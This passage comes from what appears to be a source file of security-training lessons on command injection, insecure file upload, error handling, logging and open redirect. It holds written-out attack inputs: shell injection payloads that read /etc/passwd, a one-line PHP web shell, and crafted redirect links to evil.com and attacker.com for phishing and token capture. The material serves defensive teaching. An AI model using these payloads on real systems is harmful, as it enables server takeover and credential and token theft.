execFile('ping', ['-c', '1', host], (err, stdout) => res.send(stdout));
\`\`\`

---

## Types and variants

| Variant | Description |
|---------|-------------|
| **Classic** | \`;\`, \`|\`, \`&&\`, \`||\` to chain commands. |
| **Blind** | No output to user; use \`curl\`, \`nslookup\`, or \`sleep\` for out-of-band or time-based detection. |
| **Argument injection** | Break out of quoted argument: \`"a" -o -f /etc/passwd\` in \`find\`. |
| **Template injection** | Sometimes leads to RCE (e.g. \`{{constructor.constructor('return process')()}}\` in JS). |

**Common payloads (for learning only):**
- \`; cat /etc/passwd\`
- \`| id\`
- \`&& whoami\`
- \`\`id\`\` (command substitution)
- \`$(cat flag.txt)\`
- \`; sleep 10\` (blind)

---

## Real-life examples

- **Equifax (2017)** — Apache Struts vulnerability led to command execution and massive breach.
- **Shellshock (2014)** — Bash vulnerability allowed command injection via crafted environment variables.
- **Many network and IoT devices** — Ping, traceroute, or “run script” features that pass user input to the shell.
- **CI/CD and DevOps tools** — Scripts that build commands from branch names or commit messages.

---

## Impact

- **Full server compromise:** Run any command as the app user (or root if app runs as root).
- **Data exfiltration:** \`cat\` files, dump DB, or exfiltrate via \`curl\`.
- **Pivot:** Use server to attack internal hosts.
- **Persistence:** Install backdoors, cron jobs, or SSH keys.

---

## How to prevent it

1. **Do not pass user input to a shell.** Use APIs or libraries instead of spawning \`ping\`, \`nslookup\`, etc.
2. **If you must run external commands:** Use \`execFile\` or \`spawn\` with an **array of arguments** (no shell); validate each argument (allow-list format).
3. **Never build a command string** with \`+\` or template literals and pass to \`exec\`/\`system\`/eval.
4. **Principle of least privilege:** Run the app with minimal permissions; no root.
5. **Input validation:** Strict allow-list (e.g. hostname, filename); reject \`;\`, \`|\`, \`$\`, backticks, newlines.
6. **WAF/IDS:** Can help block obvious payloads (defense in depth only).

---

## Detection

- Code review and SAST for \`exec\`, \`system\`, \`eval\`, \`child_process\` with user input.
- Manual testing: try \`; id\`, \`| cat /etc/passwd\`, \`$(whoami)\` in every parameter that might be used in a command.
- DAST with command-injection payloads.

---

## Related lab

[Practice Command Injection in the lab](/rooms/command-injection)
`,
  },
  {
    slug: "file-upload",
    title: "Insecure File Upload",
    category: "Access Control",
    difficulty: "Medium",
    content: `# Insecure File Upload

## What is it?

**Insecure file upload** is a vulnerability where the application allows users to **upload files** but does not properly **validate type, content, or destination**, or **serves uploaded files in an unsafe way**. Attackers can upload web shells (e.g. \`.php\`, \`.jsp\`), HTML with JavaScript, or malicious polyglots, and then execute or render them to achieve RCE or XSS.

This documentation is for **defensive learning only**.

---

## How it works

1. The app accepts **file uploads** (avatar, document, attachment) and stores them (e.g. in \`/uploads\` or object storage).
2. **Validation is weak:** Only client-side or by extension (e.g. \`.jpg\`); content or MIME type not verified.
3. Attacker uploads a **web shell** (\`shell.php\`) or **double-extension** (\`shell.php.jpg\`) or **polyglot** (valid image + PHP).
4. The server **executes** the file (if it’s in a web-accessible directory and the server runs scripts) or **serves** it with a dangerous Content-Type, leading to RCE or XSS.

**Vulnerable scenario:** Server stores uploads under document root and runs \`.php\`; attacker uploads \`shell.php\` with \`<?php system($_GET['cmd']); ?>\`.

**Safe approach:** Store uploads outside document root or in object storage; serve via a handler that never executes script; validate content (magic bytes, allow-list); use random filenames and no user-controlled extension.

---

## Types and variants

| Variant | Description |
|---------|-------------|
| **Execution** | Upload \`.php\`, \`.jsp\`, \`.asp\`; server executes it (RCE). |
| **XSS** | Upload \`.html\` or \`.svg\` with script; user opens it (stored XSS). |
| **Polyglot** | File valid as image and script (e.g. GIF + PHP); bypasses type checks. |
| **Path traversal** | Filename \`../../../shell.php\` to write outside intended dir. |
| **Overwrite** | Reuse filename to overwrite existing file (e.g. config). |

---

## Real-life examples

- **Many CMS and forums** — Plugins that allowed \`.php\` upload or stored files under web root; led to RCE.
- **Image hosting and social apps** — SVG or HTML uploads leading to XSS when viewed.
- **Enterprise apps** — Document upload that was stored in a runnable directory or processed by a vulnerable parser (XXE, deserialization).

---

## Impact

- **Remote code execution (RCE):** Web shell gives full control of the server.
- **XSS:** Malicious HTML/SVG executed in victims’ browsers when they view the file.
- **Malware distribution:** Upload and serve malware to other users.
- **Storage abuse:** Fill disk or abuse bandwidth.

---

## How to prevent it

1. **Store uploads outside document root** or in object storage; serve via a safe handler (e.g. redirect to signed URL) that **never** executes script.
2. **Validate content:** Check magic bytes and structure; allow-list MIME types; reject executable content.
3. **Rename files:** Use random names (UUID); do not use user-controlled filename or extension.
4. **Restrict extensions:** Allow-list only needed types (e.g. \`.pdf\`, \`.jpg\`); block \`.php\`, \`.jsp\`, \`.html\`, \`.svg\` if not required.
5. **Scan for malware:** Run antivirus or sandbox on uploads if acceptable.
6. **Content-Disposition:** Serve as \`attachment\` for user uploads to reduce XSS risk when possible.

---

## Detection

- Manual testing: upload \`.php\`, \`.html\`, \`.svg\`, polyglots, and \`../\` in filename; check if executable or reachable.
- Code review: where are uploads stored, how are they served, is extension/content validated?

---

## Related lab

[Practice Insecure File Upload in the lab](/rooms/file-upload)
`,
  },
  {
    slug: "error-handling",
    title: "Security Logging / Error Handling",
    category: "Configuration",
    difficulty: "Easy",
    content: `# Security Logging and Error Handling

## What is it?

**Improper error handling and information disclosure** occur when the application **exposes sensitive information** in error messages, stack traces, or debug output. Attackers use this to learn about the stack (framework, DB, paths), find other vulnerabilities, or retrieve secrets (e.g. API keys, connection strings) that appear in error responses or logs.

This documentation is for **defensive learning only**.

---

## How it works

1. An **error or exception** occurs (e.g. DB error, null reference, failed validation).
2. The app **returns** the raw exception message, stack trace, or environment details to the client (or logs them in a way that is later exposed).
3. The attacker **triggers** errors intentionally (invalid input, missing parameters, overflow) and collects information.
4. Stack traces reveal **paths**, **framework versions**, **SQL fragments**, or **secrets**; attacker uses this to refine attacks (e.g. SQLi, path traversal) or pivot.

**Vulnerable example:**
\`\`\`javascript
// BAD: raw exception to client
try {
  const user = await db.query('SELECT * FROM users WHERE id = ' + req.params.id);
  res.json(user);
} catch (e) {
  res.status(500).json({ error: e.message, stack: e.stack });
}
\`\`\`

**Safe approach:** Log full details server-side only; return a **generic** message to the client (e.g. “An error occurred”); never expose stack, paths, or secrets in production.

---

## Types and variants

| Variant | Description |
|---------|-------------|
| **Stack traces** | Full trace in HTML or JSON response; reveals paths and versions. |
| **DB/query errors** | Raw SQL or ORM errors; help SQLi tuning. |
| **Debug endpoints** | \`/debug\`, \`/trace\`, \`/actuator\` in production. |
| **Verbose logs** | Logs containing passwords or tokens; later exposed via log viewer or misconfiguration. |
| **Different behavior** | Different error messages for “user exists” vs “wrong password” (user enumeration). |

---

## Real-life examples

- **Many frameworks** — Default “development” error pages (Django, Rails, ASP.NET) left on in production.
- **APIs** — JSON responses with \`exception\`, \`stackTrace\`, or \`cause\` fields.
- **Cloud and containers** — Log aggregation (e.g. CloudWatch, Kibana) exposed or misconfigured; logs contained secrets.
- **SQLi and other vulns** — Error-based SQLi uses DB error content to extract data.

---

## Impact

- **Information disclosure:** Framework, OS, DB type, paths, internal hostnames.
- **Secret leakage:** Keys, passwords, or tokens in error text or logs.
- **Easier exploitation:** Attacker tunes SQLi, path traversal, or deserialization using error details.
- **User enumeration:** Different messages for valid vs invalid users (e.g. login, password reset).

---

## How to prevent it

1. **Generic user-facing messages:** In production, return a single generic message (e.g. “An error occurred”); use a unique error ID if you need to correlate with logs.
2. **Log server-side only:** Log full exception, stack, and context to a secure log store; never send them to the client.
3. **Disable debug in production:** Turn off framework debug mode and stack traces in production.
4. **Sanitize log content:** Do not log passwords, tokens, or full request bodies; redact PII.
5. **Secure log storage:** Restrict access to logs; encrypt if they contain sensitive data.
6. **Consistent error messages:** Use the same message for “user not found” and “wrong password” to avoid enumeration.

---

## Detection

- Manual testing: trigger errors (invalid ID, huge input, malformed body) and inspect responses for stack traces or secrets.
- DAST and scanners for common debug paths and verbose errors.
- Code review: search for \`res.send(e.stack)\`, \`print(exception)\`, and similar.

---

## Related lab

[Practice Error Handling in the lab](/rooms/error-handling)
`,
  },
  {
    slug: "logging",
    title: "Security Logging & Monitoring",
    category: "Configuration",
    difficulty: "Easy",
    content: `# Security Logging and Monitoring

## What is it?

**Insufficient logging and monitoring** (OWASP A09) and **sensitive data in logs** are issues where: (1) security-relevant events (logins, failures, access to sensitive data) are **not logged** or not monitored, so attacks go undetected; or (2) **sensitive data** (passwords, tokens, PII) is written to logs that are later exposed (e.g. via log viewer, backup, or misconfiguration). Attackers abuse the latter to steal secrets or PII from logs.

This documentation is for **defensive learning only**.

---

## How it works

1. The app **logs** request data (e.g. headers, body, URL) or internal state for debugging.
2. A **sensitive header or parameter** (e.g. \`X-API-Key\`, \`Authorization\`, \`password\`) is logged in plaintext.
3. Logs are **stored** in files, a DB, or a log aggregator (e.g. CloudWatch, Splunk).
4. An attacker **gains access** to logs (e.g. via another vuln, misconfiguration, or insider) and **extracts** secrets or PII. Or the app has a **log viewer** endpoint that exposes logs to unauthorized users.

**Vulnerable scenario:** App logs every request including \`Authorization\` header; attacker finds log viewer or backup and steals tokens.

**Safe approach:** Log only what is needed for security and operations; **never** log passwords, tokens, or full PII; redact or hash; restrict access to logs; monitor for anomalies.

---

## Types and variants

| Issue | Description |
|-------|-------------|
| **Secrets in logs** | API keys, passwords, session tokens logged in plaintext. |
| **PII in logs** | Full names, emails, IDs in logs; GDPR/privacy risk when logs are exposed. |
| **Log viewer exposed** | Admin or debug endpoint that serves log files to unauthorized users. |
| **No security logging** | Failed logins, access to sensitive resources, or admin actions not logged. |
| **No monitoring** | Logs exist but no alerts or dashboards; attacks not detected. |

---

## Real-life examples

- **GitHub (2022)** — Private keys logged and then exposed; led to token revocation and key rotation.
- **Many SaaS and APIs** — Debug logging of request bodies or headers in production; logs contained API keys or passwords; exposed via log aggregation or backup.
- **Healthcare and finance** — PII or PHI in logs; compliance violations and fines when logs were breached or shared.

---

## Impact

- **Secret theft:** Tokens or API keys from logs used to access other systems or impersonate users.
- **Privacy breach:** PII in logs exposed to unauthorized parties.
- **Delayed detection:** Lack of logging/monitoring allows prolonged attacks (e.g. credential stuffing, data exfiltration) without alerting.
- **Compliance:** GDPR, HIPAA, PCI-DSS require secure handling of PII and audit trails.

---

## How to prevent it

1. **Do not log secrets:** Never log passwords, tokens, API keys, or full authorization headers; redact or omit.
2. **Minimize PII in logs:** Log only IDs or hashes where possible; redact or mask if full data is required.
3. **Structured logging:** Use structured fields (e.g. JSON) and standard levels; avoid dumping raw request/response.
4. **Secure log storage:** Restrict access; encrypt logs at rest; short retention where appropriate.
5. **No log viewer in production** for untrusted users; if needed, restrict by role and audit access.
6. **Monitor and alert:** Log security events (failed logins, privilege changes, access to sensitive data); set up alerts and review regularly.

---

## Detection

- Manual testing: send a request with a custom header (e.g. \`X-Flag: secret\`); trigger log viewer or check if logs are exposed elsewhere; confirm header does not appear in logs or viewer.
- Code review: search for \`log(request.headers)\`, \`log(body)\`, \`console.log(secret)\`.
- Grep logs (in test) for password, token, key, and PII patterns.

---

## Related lab

[Practice Logging in the lab](/rooms/logging)
`,
  },
  {
    slug: "open-redirect",
    title: "Open Redirect",
    category: "Access Control",
    difficulty: "Medium",
    content: `# Open Redirect (Unvalidated Redirects and Forwards)

## What is it?

**Open redirect** (OWASP A01 related, unvalidated redirects) is a vulnerability where the application **redirects** the user to a URL that is **fully or partly under the attacker’s control**. Attackers use this to **phish** users (e.g. \`https://trusted.com/redirect?url=https://evil.com\`) or to **abuse OAuth/callbacks** by supplying a redirect_uri that points to an attacker-controlled or internal endpoint, stealing tokens or triggering unintended behavior.

This documentation is for **defensive learning only**.

---

## How it works

1. The app has a **redirect** parameter (e.g. \`?url=\`, \`?next=\`, \`?return=\`) or uses a **callback URL** in OAuth/payment flows.
2. The server **does not validate** that the target URL is allowed (same origin or allow-list).
3. The attacker **crafts a link**: \`https://trusted.com/redirect?url=https://evil.com\` or \`https://trusted.com/oauth/callback?redirect_uri=https://attacker.com/capture\`.
4. The user clicks the link; the trusted site redirects to the attacker’s site (phishing) or the attacker receives a token in the callback (OAuth/credential theft).

**Vulnerable example:**
\`\`\`javascript
// BAD: user-controlled redirect
const url = req.query.url;
res.redirect(url);  // attacker: url=https://evil.com
\`\`\`

**Safe example:**
\`\`\`javascript
// GOOD: allow-list or relative path only
const url = req.query.return;
const allowed = ['/dashboard', '/profile', '/'];
if (allowed.includes(url)) res.redirect(url);
else res.redirect('/');
\`\`\`

---

## Types and variants

| Variant | Description |
|---------|-------------|
| **Phishing** | User thinks they are on trusted site; redirected to fake login or malware. |
| **OAuth / callback abuse** | \`redirect_uri\` or \`return_url\` set to attacker; token or code sent to attacker. |
| **Internal redirect** | \`url=internal/admin\` or \`url=http://169.254.169.254\` to access internal resources (can overlap with SSRF). |
| **Header injection** | CRLF in URL to inject headers (e.g. \`Set-Cookie\`) or additional response (less common with modern frameworks). |

---

## Real-life examples

- **Many OAuth implementations** — Weak \`redirect_uri\` validation allowed token/code to be sent to attacker-controlled domain.
- **Banks and e-commerce** — “Return to merchant” or “Continue shopping” that accepted full URL; used in phishing.
- **Single sign-on (SSO)** — Open redirect in logout or login flow used to phish credentials.
- **Password reset** — \`next\` or \`return\` parameter pointing to attacker site after reset.

---

## Impact

- **Phishing:** Users believe they are on a trusted domain; enter credentials or download malware.
- **Token theft:** OAuth or payment callback sends code/token to attacker; account takeover.
- **Trust abuse:** Attacker’s link starts with \`https://trusted.com\`; users and filters may trust it.
- **Internal access:** If server follows redirects, open redirect can be chained with SSRF (e.g. redirect to metadata URL).

---

## How to prevent it

1. **Allow-list redirect targets:** Only allow relative paths or a fixed list of full URLs (same site or known partners); reject everything else.
2. **Do not use user input as full URL** for redirects; map a token to a server-side URL (e.g. \`?return=home\` → \`/dashboard\`).
3. **OAuth:** Strictly validate \`redirect_uri\` against pre-registered URIs (exact match or known suffix per standard).
4. **Same-origin by default:** If you must support external redirects, require explicit allow-list and user confirmation where appropriate.
5. **Avoid redirects for sensitive flows** when possible; use POST or in-app navigation instead.

---

## Detection

- Manual testing: try \`?url=https://evil.com\`, \`?url=//evil.com\`, \`?url=/\\evil.com\`, and \`?url=internal\` on every redirect parameter.
- For OAuth: test \`redirect_uri\` with attacker domain and with internal URLs (if server follows redirects).

---

## Related lab

[Practice Open Redirect in the lab](/rooms/open-redirect)
`,
  },
];
